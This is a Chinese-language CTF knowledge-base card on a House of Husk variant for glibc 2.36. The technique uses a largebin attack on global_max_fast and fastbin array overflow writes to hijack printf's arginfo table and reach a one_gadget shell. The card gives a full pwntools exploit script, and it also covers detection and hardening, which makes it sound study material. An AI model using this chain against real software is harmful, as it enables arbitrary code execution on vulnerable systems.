---
id: binary-pwn-heap-house-of-husk-largebin-global-max-fast-printf-spec-trigger
title: House of Husk 变体（glibc 2.36）：largebin attack 放大 global_max_fast 后借 fastbin 数组越界改写 printf 两张注册表，按程序自有格式符（%d）触发 one_gadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: house-of-husk-largebin-global-max-fast-spec-trigger
tags:
- pwn
- heap
- glibc
- glibc236
- house-of-husk
- largebin-attack
- global-max-fast
- fastbin
- printf-arginfo-table
- one-gadget
- ctf
cve: []
severity: high
confidence: high
status: verified
affected_versions: glibc ≤2.36（原文：2.36 及以下可用，2.36 后注册函数项长度由 2 字节改为 1 字节；例题 libc 2.36）
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1144
  verified_at: '2026-12-13T10:31:18+08:00'
  notes: 已对照原文与17张图核对：printf 慢路径调用点、largebin attack 写 global_max_fast、fastbin 数组越界改写 __printf_function_table/__printf_arginfo_table、按 %d(0x64) 偏移伪造 one_gadget 并 call rax 拿 shell 的链路均与原文一致；affected_versions 按原文仅 2.36 及以下可用的口径补设；与既有 unsorted bin 版 House of Husk 卡并列保留成立
url: /docs/binary/pwn/heap/binary-pwn-heap-house-of-husk-largebin-global-max-fast-printf-spec-trigger/
draft: false
kb_aliases:
- House of Husk largebin 变体
- largebin attack 改 global_max_fast
- fastbin 数组越界写 printf 表
- __printf_arginfo_table 伪造 one_gadget
- printf 格式符触发 House of Husk
- glibc 2.36 House of Husk
---

## 一句话结论

House of Husk 的 largebin 版本：先用 UAF 泄露 libc，再用 largebin attack 把一个堆指针写进 `global_max_fast`（数值极大），此后凡大小小于它的 chunk 释放时都会进入 fastbin；精心选择两个 chunk 的大小，使其 free 后命中的 fastbin 数组下标越界，正好把堆指针写到 libc 数据段里的 `__printf_function_table`/`__printf_arginfo_table` 两个全局表指针上；在堆上伪造 `__printf_arginfo_table`，把后续 `printf` 格式串里用到的说明符（本例 `%d`，索引 `'d'=0x64`）偏移处填 one_gadget，程序再次打印 `invalid choice 123` 时即在 `__parse_one_specmb` 中 `call rax` 拿到 shell。

## 原理

- **调用链与两个表**：`printf` 在 `__printf_function_table != NULL` 时进入慢路径 `__vfprintf_internal → printf_positional`，解析格式串时先走 `__parse_one_specmb`；其中条件是 `__printf_function_table == NULL || spec > UCHAR_MAX || __printf_arginfo_table[spec] == NULL || (*__printf_arginfo_table[spec])(&spec->info,1,&type,&size) < 0`，全部满足才回落内置处理。只要把 `__printf_function_table` 置非空、`__printf_arginfo_table` 指向可控内存且 `[spec]` 非空，就会调用 `__printf_arginfo_table[spec]` 处的函数指针——这是本手法的一次可控调用点。另一条路径是 `printf_positional` 里直接调 `__printf_function_table[spec]`，但它之前必经的 `__parse_one_specmb` 同样要求 arginfo 表项有效，否则先崩；因此只伪造 `__printf_arginfo_table` 一条链更省事。
- **spec 由程序自己决定**：不需要人为构造 `%x` 格式串，选取程序里必然出现的格式符即可。本例菜单默认分支打印 `printf("invalid choice %d.\n", choice)`，输入 `123` 使其执行；`%d` 的 spec 是 `'d'=0x64`，故 one_gadget 写在伪造表的 `0x64*8` 偏移，触发时 `rdx=0x64`、`rcx=表地址`、`call rax` 直达 one_gadget（最终 `execve("/bin/sh")`）。
- **为什么要增大 global_max_fast**：fastbin 的入口判断是 chunk 大小不超过 `global_max_fast`（默认 0x80）。把它改成一个巨大数值后，原本应进 unsorted/large bin 的大 chunk 也会被当作 fastbin 处理；`free` 时 `main_arena.fastbinsY[size/0x10]` 会被写入该 chunk 的地址，而下标 `size/0x10` 没有上限检查——下标越界后，数组元素地址可以落到 libc 数据段中任意位置，包括这两张 printf 注册表指针。
- **largebin attack 的写入**：释放一个位于 largebin 的 chunk，把它的 `bk_nextsize` 改成 `&global_max_fast - 0x20`；再释放/插入一个更小的 largebin chunk，插入逻辑执行 `chunk->bk_nextsize->fd_nextsize = chunk`，把一个堆地址（数值极大）写进 `global_max_fast`，从而把阈值放大。
- **选大小把 fastbin slot 对准目标**：`main_arena.fastbinsY[i]` 地址为 `main_arena + 0x10 + i*8`，令其等于目标地址 `T` 得 `i = (T - (main_arena + 0x10))/8`；chunk 请求大小取 `size = i*0x10`，即 `size = (T - (main_arena + 0x10)) * 2 + 0x10`（`+0x10` 对应 chunk 头与对齐）。按此申请并释放两个 chunk，就会把堆地址分别写进 `__printf_arginfo_table` 与 `__printf_function_table`。
- **堆上伪造表**：`__printf_arginfo_table` 被改成指向堆块后，该堆块内容即表体；把 `[spec]`（本例 0x64）写成 one_gadget 地址，其余位置补 0（尤其不能影响 `__parse_one_specmb` 的判空），`__printf_function_table` 只需是个非零垃圾值即可让 printf 走慢路径。
- **版本边界**：原文称该手法在 glibc 2.36 及以下可用，2.36 之后注册函数表的项长度由 2 字节变为 1 字节，可覆盖/可触发的 spec 范围变窄；示例直接用 libc 2.36 的符号偏移完成利用。

## 触发条件

- 目标为 glibc ≤ 2.36（原文口径），程序为动态链接或可取得 `__printf_function_table`、`__printf_arginfo_table`、`main_arena`、`global_max_fast` 的地址/偏移。
- 存在 UAF/越界写等堆原语，能完成 libc 泄露与 largebin attack（构造 `bk_nextsize` 后插入更小 chunk）。
- 能申请/释放任意大尺寸 chunk（受 `global_max_fast` 放大后的 fastbin 路径影响），且之后程序会执行一次受攻击者影响的 `printf` 系列调用。
- 已知程序内会出现的格式说明符（如 `%d`），以便在伪造表对应下标放 one_gadget。

## 利用步骤

1. 用 UAF 泄露 libc 基址：申请 0x418/0x428 等大 chunk 并释放其中一个进 unsorted bin，`show` 读 fd 指针，减去已知偏移（示例 `-0x1d1cc0`，按目标 libc 调整）。
2. 记录 `main_arena`、`global_max_fast`、`__printf_arginfo_table`、`__printf_function_table` 相对 libc 基址的偏移。
3. 布置 largebin attack：申请大 chunk 放入 largebin，改写其 `bk_nextsize = &global_max_fast - 0x20`，再触发一次较小 chunk 的插入，使一个堆地址写入 `global_max_fast`，阈值被放大。
4. 按公式 `size = (T - (main_arena + 0x10)) * 2 + 0x10` 分别为 `T = __printf_arginfo_table`、`__printf_function_table` 申请两个 chunk，并各配一个小 chunk 防止合并；`free` 这两个大 chunk，让 fastbin 数组越界把堆地址写入两张表指针。
5. 在 `__printf_arginfo_table` 现在指向的堆块中，把格式符下标（如 `'d' = 0x64`）处写成 one_gadget 地址，其余补零；保持 `__printf_function_table` 非零。
6. 触发程序自身的 `printf`（本例向菜单输入 `123` 走 `default: printf("invalid choice %d.\n", choice)`），在 `__parse_one_specmb` 的 `call rax` 处命中 one_gadget，拿到 shell。
7. 失败时用 gdb 在 `printf`、`buffered_vfprintf`、`printf_positional`、`__parse_one_specmb` 下断点核对：`__printf_function_table` 是否非零、`__printf_arginfo_table` 是否指向堆、`[spec]` 是否为 one_gadget、fastbin 大小计算是否与目标 libc 的 `main_arena` 偏移匹配。

## PoC

```python
from pwn import *

libc = ELF("./libc.so.6")  # glibc 2.36
io = process(["./ld-linux-x86-64.so.2", "./pwn"], env={"LD_PRELOAD": "./libc.so.6"})

def add(i, sz): io.sendafter("choice:", "1"); io.sendafter("index:", str(i)); io.sendafter("size:", str(sz))
def free(i):    io.sendafter("choice:", "2"); io.sendafter("index:", str(i))
def edit(i, c): io.sendafter("choice:", "3"); io.sendafter("index:", str(i)); io.sendafter("length:", str(len(c))); io.sendafter("content:", c)
def show(i):    io.sendafter("choice:", "4"); io.sendafter("index:", str(i))

# 1) UAF 泄露 libc
add(0, 0x418); add(1, 0x18); add(2, 0x428); add(3, 0x18)
free(2); show(2)
libc.address = u64(io.recvuntil(b"\x7f")[-6:].ljust(8, b"\x00")) - 0x1d1cc0

# 2) 提前申请两个“对准表指针”的大 chunk（按目标偏移计算大小）
add(4, (libc.sym['__printf_arginfo_table'] - (libc.sym['main_arena'] + 0x10)) * 2 + 0x10)
add(5, 0x18)
add(6, (libc.sym['__printf_function_table'] - (libc.sym['main_arena'] + 0x10)) * 2 + 0x10)
add(7, 0x18)

# 3) largebin attack 放大 global_max_fast
add(10, 0x500)
edit(2, p64(0) * 3 + p64(libc.sym['global_max_fast'] - 0x20))
free(0); add(10, 0x500)

# 4) 伪造 arginfo 表：'d'(0x64) 下标放 one_gadget，free 两个大 chunk 把表指针改成堆地址
one_gadget = libc.address + 0xd3361
edit(4, (ord('d') * 8 - 0x10) * b"\x00" + p64(one_gadget))
free(4); free(6)

# 5) 触发程序自带 printf("invalid choice %d.\n", choice)
io.sendafter("choice:", "123")
io.interactive()
```

关键点：`edit(4, ...)` 的填充长度按 `spec*8` 计算（`'d'*8 - 0x10` 是对齐修正），使 one_gadget 恰好落在伪造表的 `[0x64]`；`free(4)`/`free(6)` 后两张全局表指针被 fastbin 越界写覆盖为堆地址；触发后 `__parse_one_specmb+1185` 的 `call rax` 进入 `maybe_script_execute` 的 `execve("/bin/sh")`。

## 变体与关联

- **unsorted bin 版**：同样放大 `global_max_fast`，但用 unsorted bin attack 写入；其余快表伪造与触发链一致的版本见 [[binary-pwn-heap-house-of-husk-printf-arginfo-table-global-max-fast-onegadget]]（该卡版本口径为 glibc 2.23–2.35，触发 `%X`）。
- **通用 House of Husk**：不依赖 `global_max_fast`，用 largebin attack/.bss 大块写直接把两张表改掉，可用 `%s` 触发或借 `__stack_chk_fail` 打印 `argv[0]` 泄露，见 [[binary-pwn-heap-house-of-husk-printf-arginfo-table]]。
- **largebin attack 本体**：版本差异与插入检查见 [[binary-pwn-heap-largebin-attack-version-diff-smaller-insert-bypass]]、[[binary-pwn-heap-largebin-attack-glibc231-middle-insert-checks]]；unsorted bin attack 基础见 [[binary-pwn-heap-unsorted-bin-attack-arbitrary-address-write]]。
- **glibc 2.36 之后的限制**：原文称注册项长度由 2 字节改为 1 字节，可触发的 spec 范围收窄；若目标为更高版本，需要重新评估该链或回到通用表劫持路线。
- **同类 fastbin 越界技巧**：用超过默认阈值的 chunk 把 fastbin 数组当作任意写目标的思路与 [[binary-pwn-heap-unsorted-bin-global-max-fast-bss-fake-fastbin-free-hook]] 同源，但目标分别为 free_hook 与 printf 注册表。

## 检测与防御

- **利用面收敛**：glibc 2.37+ 升级（按原文口径 2.36 后注册项长度变化限制该手法）；开启 `glibc.malloc.tcache_count` 等不影响本链，关键仍是消除 UAF/越界写等初始堆原语。
- **加固**：编译启用 `FORTIFY_SOURCE`、Full RELRO、PIE、Canary 只能提高门槛，无法保护 libc 数据段中的 printf 注册表；根本在于修复堆漏洞、避免在 UAF 后继续使用格式化输出。
- **检测/排查**：进程崩溃在 `__parse_one_specmb` 的 `call rax` 附近、`__printf_function_table` 非零而程序从未注册自定义 printf 说明符、`global_max_fast` 为异常大值（超过正常 chunk 上限）、largebin 链表指针被改写等均为该链特征；生产环境禁用/审计 `__register_printf_function` 的使用，并对异常堆行为加监控。
